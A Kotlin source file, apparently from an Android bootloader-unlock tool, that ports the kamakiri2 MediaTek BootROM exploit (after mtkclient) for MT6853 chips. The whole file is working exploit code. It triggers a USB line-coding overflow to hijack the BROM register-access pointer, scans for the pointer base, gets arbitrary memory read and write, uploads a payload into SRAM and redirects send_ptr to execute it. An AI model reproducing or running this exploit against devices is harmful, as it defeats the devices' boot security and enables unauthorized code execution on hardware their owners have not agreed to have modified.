// ============================================================
// Kamakiri.kt — kamakiri2 移植（MT6853/0x996）
// 依据 bkerler/mtkclient: Library/Exploit/kamakiri2.py + exploit_handler.py
// 关键点：
//   · linecode 走 (0xA1,0x21) 读 7B + 补 0 → 8B
//   · SET_LINE_CODING = linecode(8) + u32le(addr) = 12B（不是 13B）
//   · 每次读写前做两组溢出：+5,+6,+7 然后 -2,-3,-4
// ============================================================
package com.fastbootunlock.mtk

import android.hardware.usb.UsbDeviceConnection
import android.util.Log

private const val TAG = "Kamakiri"

class Kamakiri(private val conn: UsbDeviceConnection, private val port: AndroidUsbPort) {

    companion object {
        var uiLog: ((String) -> Unit)? = null
        private fun log(m: String) { Log.i(TAG, m); runCatching { uiLog?.invoke(m) } }

        const val BROM_PAYLOAD_ADDR = 0x100A00
        const val REG_PTR = 0xEF24          // brom_register_access[0][1]
        const val SEND_PTR_A = 0x10288C     // send_ptr 元组第一个
        const val SEND_PTR_B = 0xEA64       // send_ptr 元组第二个
        const val WATCHDOG = 0x10007000
        const val UART = 0x11002000
        const val ACK = 0xA1A2A3A4.toInt()
    }

    private var linecode: ByteArray? = null
    /** 寄存器访问指针基址，可由 /sdcard/Download/DSH-Go/kaddr.txt 覆盖 */
    var regPtrBase: Int = REG_PTR

    private fun be32(v: Int) = byteArrayOf(
        ((v ushr 24) and 0xFF).toByte(), ((v ushr 16) and 0xFF).toByte(),
        ((v ushr 8) and 0xFF).toByte(), (v and 0xFF).toByte())

    private fun le32(v: Int) = byteArrayOf(
        (v and 0xFF).toByte(), ((v ushr 8) and 0xFF).toByte(),
        ((v ushr 16) and 0xFF).toByte(), ((v ushr 24) and 0xFF).toByte())

    private fun le32At(b: ByteArray, o: Int) =
        (b[o].toInt() and 0xFF) or ((b[o + 1].toInt() and 0xFF) shl 8) or
                ((b[o + 2].toInt() and 0xFF) shl 16) or ((b[o + 3].toInt() and 0xFF) shl 24)

    /** 读一次 linecode 并缓存（8 字节） */
    private fun lc(): ByteArray? {
        linecode?.let { return it }
        val b = ByteArray(7)
        val n = try { conn.controlTransfer(0xA1, 0x21, 0, 0, b, 0, 7, 2000) } catch (e: Exception) { -1 }
        log("GET_LINE_CODING(0xA1,0x21) n=$n 内容=${b.joinToString("") { "%02X".format(it) }}")
        if (n != 7) { log("GET_LINE_CODING 失败 n=$n"); return null }
        val out = ByteArray(8)
        System.arraycopy(b, 0, out, 0, 7)
        out[7] = 0
        linecode = out
        return out
    }

    /** 单次溢出原语：把 addr 写进 BROM 栈 */
    private fun kamakiri2(addr: Int): Boolean {
        val l = lc() ?: return false
        return try {
            val buf = ByteArray(12)
            System.arraycopy(l, 0, buf, 0, 8)
            val a = le32(addr)
            System.arraycopy(a, 0, buf, 8, 4)
            val w = conn.controlTransfer(0x21, 0x20, 0, 0, buf, 0, 12, 2000)
            lastOverflowWrite = w
            // GET_DESCRIPTOR 会 STALL —— 这是触发点，之后必须清 STALL，否则后续 bulk 全 -1
            val g = conn.controlTransfer(0x80, 0x06, 0x02FF, 0, ByteArray(9), 0, 9, 2000)
            if (addr == REG_PTR + 5) log("触发 GET_DESCRIPTOR → g=$g")
            port.clearHalt(port.outEndpointAddress())
            port.clearHalt(port.inEndpointAddress())
            true
        } catch (e: Exception) { log("kamakiri2 异常: ${e.message}"); false }
    }

    /** 两组溢出，把 brom_register_access 的入口指针指向我们的栈数据 */
    private var lastOverflowWrite = 0

    private fun armDa(addr: Int) {
        for (i in 0..2) kamakiri2(regPtrBase + 5 + i)          // +5,+6,+7
        if (addr < 0x40) for (i in 0..3) kamakiri2(regPtrBase - 2 - i)   // -2..-5
        else for (i in 0..2) kamakiri2(regPtrBase - 2 - i)              // -2,-3,-4
        Thread.sleep(30)
        log("[K] 溢出组完成（未清 STALL，与 mtkclient 一致），最后一次 SET_LINE_CODING 返回 $lastOverflowWrite")
    }

    /** 溢出后探活：0xFD 是否还正常 */
    fun probeAfterOverflow(): Int? {
        return try {
            port.write(byteArrayOf(0xFD.toByte()))
            val r = port.readSome(5, 1500)
            val code = if (r.size >= 3) ((r[1].toInt() and 0xFF) shl 8) or (r[2].toInt() and 0xFF) else -1
            log("[K] 溢出后 0xFD → ${r.size}B ${r.joinToString("") { "%02X".format(it) }} (芯片码 0x%04X)".format(code))
            if (r.isEmpty()) null else code
        } catch (e: Exception) { log("[K] 0xFD 探活异常: ${e.message}"); null }
    }

    /** 0xDA 寄存器读写（mode 0=读 1=写） */
    private fun regAccess(address: Int, length: Int, data: ByteArray?, mode: Int): ByteArray? {
        return try {
            port.write(byteArrayOf(0xDA.toByte()))
            val ech = port.readByteOrNull()
            if (ech == null) { log("[K] 0xDA 无回显（被安全策略挡）"); return null }
            val ev = ech.toInt() and 0xFF
            if (ev != 0xDA) log("[K] 0xDA 回显 0x%02X（继续）".format(ev))
            fun echo32(v: Int): Boolean {
                port.write(be32(v))
                val r = port.readExact(4)
                return r.contentEquals(be32(v))
            }
            if (!echo32(mode)) { log("mode echo 不符"); return null }
            if (!echo32(address)) { log("addr echo 不符"); return null }
            if (!echo32(length)) { log("len echo 不符"); return null }
            val st = port.readExact(2)
            val status = (st[0].toInt() and 0xFF) or ((st[1].toInt() and 0xFF) shl 8)
            if (status != 0) { log("regAccess 状态 0x%04X (addr=0x%X)".format(status, address)); return null }
            var out: ByteArray? = null
            if (mode == 0) out = port.readExact(length) else port.write(data!!)
            val st2 = port.readExact(2)
            val s2 = (st2[0].toInt() and 0xFF) or ((st2[1].toInt() and 0xFF) shl 8)
            if (s2 != 0) { log("regAccess 二次状态 0x%04X".format(s2)); return null }
            out
        } catch (e: Exception) { log("regAccess 异常: ${e.message}"); null }
    }

    /** 预热：0xDA 读 1 字节 + 0xD1 读 watchdog+0x50（失败无害） */
    private fun warmup() {
        runCatching { regAccess(0, 1, null, 0) }
        runCatching {
            port.write(byteArrayOf(0xD1.toByte()))
            port.write(be32(WATCHDOG + 0x50))
            port.write(be32(1))
            port.readExact(4)
            port.readExact(2)
        }
    }

    fun read32(addr: Int): Int? {
        armDa(addr)
        val a = if (addr < 0x40) addr else addr - 0x40
        val d = regAccess(a, 4, null, 0) ?: return null
        return le32At(d, 0)
    }

    fun writeMem(addr: Int, data: ByteArray): Boolean {
        armDa(addr)
        val a = if (addr < 0x40) addr else addr - 0x40
        return regAccess(a, data.size, data, 1) != null
    }

    /** 4 字节对齐 + watchdog/uart 补丁（等价 fix_payload，安全路径不追加签名占位） */
    fun fixPayload(src: ByteArray): ByteArray {
        var p = src.copyOf(src.size)
        if (p.size >= 8) {
            val ua = le32At(p, p.size - 8); val wd = le32At(p, p.size - 4)
            if (wd == 0x10007000) { val b = le32(WATCHDOG); for (i in 0..3) p[p.size - 4 + i] = b[i] }
            if (ua == 0x11002000) { val b = le32(UART); for (i in 0..3) p[p.size - 8 + i] = b[i] }
        }
        while (p.size % 4 != 0) p += 0
        return p
    }

    /** 探测 send_ptr：读两个候选地址，返回落在 SRAM 的那个 */
    fun probeSendPtr(): Int? {
        val a = read32(SEND_PTR_A)
        val b = read32(SEND_PTR_B)
        log("send_ptr 候选: 0x%08X → %s, 0x%08X → %s".format(
            SEND_PTR_A, a?.let { "0x%08X".format(it) } ?: "读失败",
            SEND_PTR_B, b?.let { "0x%08X".format(it) } ?: "读失败"))
        val inSram = listOf(a, b).filterNotNull().firstOrNull { it in 0x00100000..0x001FFFFF }
        if (inSram == null) log("两个候选都不像 SRAM 指针")
        return inSram
    }

    /** 扫描寄存器访问 resume 基址：逐个试，看 0xDA 是否能回显 */
    fun scanRegBase(from: Int, to: Int, step: Int = 4): Int? {
        var base = from
        var tried = 0
        while (base <= to) {
            val okCtrl = try {
                // 该基址下做一组溢出
                for (i in 0..2) kamakiri2(base + 5 + i)
                for (i in 0..2) kamakiri2(base - 2 - i)
                true
            } catch (e: Exception) { false }
            if (!okCtrl) { log("[SCAN] 控制传输失败 @0x%X，停止".format(base)); return null }

            // 探 0xDA
            val hit = try {
                port.write(byteArrayOf(0xDA.toByte()))
                val b = port.readByteOrNull()
                b != null && (b.toInt() and 0xFF) == 0xDA
            } catch (e: Exception) { false }

            tried++
            if (hit) { log("[SCAN] ★ 命中 0x%X（试了 %d 个）".format(base, tried)); return base }
            if (tried % 16 == 0) log("[SCAN] 已试 %d 个，当前 0x%X".format(tried, base))
            base += step
        }
        log("[SCAN] 扫描完 %d 个基址，无命中".format(tried))
        return null
    }

    fun runPayload(payloadRaw: ByteArray, payloadAddr: Int = BROM_PAYLOAD_ADDR): Boolean {
        val payload = fixPayload(payloadRaw)
        return try {
            if (lc() == null) { log("linecode 读取失败，放弃"); return false }
            runCatching {
                val f = java.io.File("/sdcard/Download/DSH-Go/kaddr.txt")
                if (f.exists()) {
                    val s = f.readText().trim().removePrefix("0x").removePrefix("0X")
                    val v = s.toInt(16)
                    if (v != regPtrBase) { regPtrBase = v; log("使用 kaddr.txt 基址 0x%X".format(v)) }
                }
            }
            log("寄存器访问基址 = 0x%X".format(regPtrBase))
            val ptr = probeSendPtr() ?: run { log("send_ptr 探测失败"); return false }
            val ptrSend = ptr + 8
            log("send_ptr=0x%08X → 改写 0x%08X".format(ptr, ptrSend))

            log("写 payload ${payload.size} 字节 → 0x%08X".format(payloadAddr))
            if (!writeMem(payloadAddr, payload)) { log("payload 写入失败"); return false }

            log("劫持 send_ptr")
            if (!writeMem(ptrSend, le32(payloadAddr))) { log("send_ptr 写入失败"); return false }

            Thread.sleep(200)
            port.setTimeout(5000)
            try {
                val ack = port.readExact(4)
                val v = ((ack[0].toInt() and 0xFF) shl 24) or ((ack[1].toInt() and 0xFF) shl 16) or
                        ((ack[2].toInt() and 0xFF) shl 8) or (ack[3].toInt() and 0xFF)
                log("ACK = 0x%08X (期望 0xA1A2A3A4)".format(v))
                return v == ACK
            } catch (e: Exception) {
                log("ACK 超时 —— payload 可能没跑"); return false
            } finally { port.setTimeout(MtkTimeouts.MAX_TIMEOUT) }
        } catch (e: Exception) { log("runPayload 异常: ${e.message}"); false }
    }
}
